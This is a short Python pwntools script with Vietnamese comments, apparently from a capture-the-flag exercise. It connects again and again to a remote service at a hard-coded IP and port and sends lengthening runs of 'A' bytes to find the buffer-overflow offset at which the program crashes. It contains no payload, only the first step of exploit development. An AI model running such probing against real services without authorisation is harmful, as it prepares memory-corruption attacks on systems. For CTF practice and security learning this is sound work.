from pwn import *

context.log_level = 'error'
HOST = '34.62.69.250'
PORT = 41051

for i in range(10, 60):
    r = remote(HOST, PORT)
    r.recvuntil(b'Input: ')
    
    # Thử gửi lượng byte tăng dần
    r.sendline(b'A' * i) 
    
    try:
        response = r.recvall(timeout=1)
        if b'Return reached safely' not in response:
            print(f"[+] Phát hiện Crash ở độ dài (offset): {i} bytes!")
            r.close()
            break
    except EOFError:
        print(f"[+] Phát hiện Crash ở độ dài (offset): {i} bytes!")
        r.close()
        break
    r.close()